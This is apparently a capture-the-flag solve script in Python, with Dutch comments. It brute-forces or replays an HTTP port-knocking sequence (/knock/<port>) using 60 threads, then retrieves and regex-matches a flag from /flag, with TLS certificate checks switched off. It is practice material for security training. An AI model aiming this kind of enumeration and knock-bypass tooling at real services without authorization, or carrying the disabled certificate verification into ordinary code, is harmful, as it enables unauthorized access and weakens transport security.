#!/usr/bin/env python3
"""
portknock.py - port-knocking via HTTP (GET /knock/<port>), dan /flag lezen.
Twee modi: vaste sequence, of SCANNEN welke poort afwijkt. Geen externe libs.

Gebruik:
  # vaste reeks kloppen en /flag halen:
  python3 portknock.py https://host --seq 9001,9002,9003
  # SCAN: elke poort proberen, de niet-404 is de juiste, dan /flag:
  python3 portknock.py https://host --scan 1-65535
Opties: --knock-path /knock, --flag-path /flag, --workers 60, --error-code 404,
        --retries 5, --conf knockd.conf
Let op: gebruik het https-adres (nginx stuurt http -> https door). Cert wordt genegeerd.
"""
import sys, re, ssl, time, argparse, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor
FLAGRE=re.compile(r"(cns|CTF|flag)\{[^}]*\}")
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE

def req(url):
    try:
        with urllib.request.urlopen(url,context=CTX) as r: return r.status,r.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e: return e.code,e.read().decode("utf-8","replace")
    except Exception as e: return None,str(e)

def parse_conf(text):
    s=re.search(r"sequence\s*=\s*([0-9,\s]+)",text); st=re.search(r"seq_timeout\s*=\s*(\d+)",text)
    return ([p.strip() for p in s.group(1).split(",") if p.strip()] if s else None,
            int(st.group(1)) if st else None)

def do_knock_seq(base,kp,fp,ports,retries):
    for attempt in range(retries):
        t0=time.time()
        for p in ports: req(f"{base}{kp}/{p}")
        code,body=req(f"{base}{fp}")
        m=FLAGRE.search(body)
        if m: print(f"[+] reeks {ports} -> FLAG: {m.group(0)}"); return True
        print(f"[{attempt}] /flag gaf HTTP {code} (klop {time.time()-t0:.2f}s) — opnieuw...")
        time.sleep(1)
    return False

def do_scan(base,kp,fp,lo,hi,workers,errcode):
    print(f"[*] scan {lo}-{hi} op {base}{kp}/<port> (niet-{errcode} = interessant)")
    found=[]
    def probe(p):
        code,_=req(f"{base}{kp}/{p}")
        if code is not None and code!=errcode:
            print(f"    poort {p} -> HTTP {code}")
            found.append(p)
    with ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(probe,range(lo,hi+1)))
    if not found:
        print("[-] geen afwijkende poort gevonden; verbreed het bereik of check --error-code."); return False
    # probeer /flag na elke gevonden poort (en na allemaal samen, als het een reeks is)
    for p in found:
        req(f"{base}{kp}/{p}"); code,body=req(f"{base}{fp}")
        m=FLAGRE.search(body)
        if m: print(f"\n[+] poort {p} opent /flag -> FLAG: {m.group(0)}"); return True
    for p in found: req(f"{base}{kp}/{p}")
    code,body=req(f"{base}{fp}"); m=FLAGRE.search(body)
    if m: print(f"\n[+] reeks {found} opent /flag -> FLAG: {m.group(0)}"); return True
    print(f"[!] afwijkende poort(en) {found} gevonden, maar /flag gaf nog geen flag (HTTP {code}).")
    print("    Probeer die poort(en) in volgorde te knocken, of check de /flag-timing.")
    return False

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("base")
    ap.add_argument("--seq"); ap.add_argument("--scan"); ap.add_argument("--conf")
    ap.add_argument("--knock-path",default="/knock"); ap.add_argument("--flag-path",default="/flag")
    ap.add_argument("--workers",type=int,default=60); ap.add_argument("--error-code",type=int,default=404)
    ap.add_argument("--retries",type=int,default=5)
    a=ap.parse_args(); base=a.base.rstrip("/")
    if a.scan:
        lo,hi=(int(x) for x in a.scan.split("-")); do_scan(base,a.knock_path,a.flag_path,lo,hi,a.workers,a.error_code)
    else:
        ports=None
        if a.conf: ports,_=parse_conf(open(a.conf).read())
        if a.seq: ports=[p.strip() for p in a.seq.split(",")]
        if not ports: ports=["9001","9002","9003"]
        do_knock_seq(base,a.knock_path,a.flag_path,ports,a.retries)

if __name__=="__main__": main()


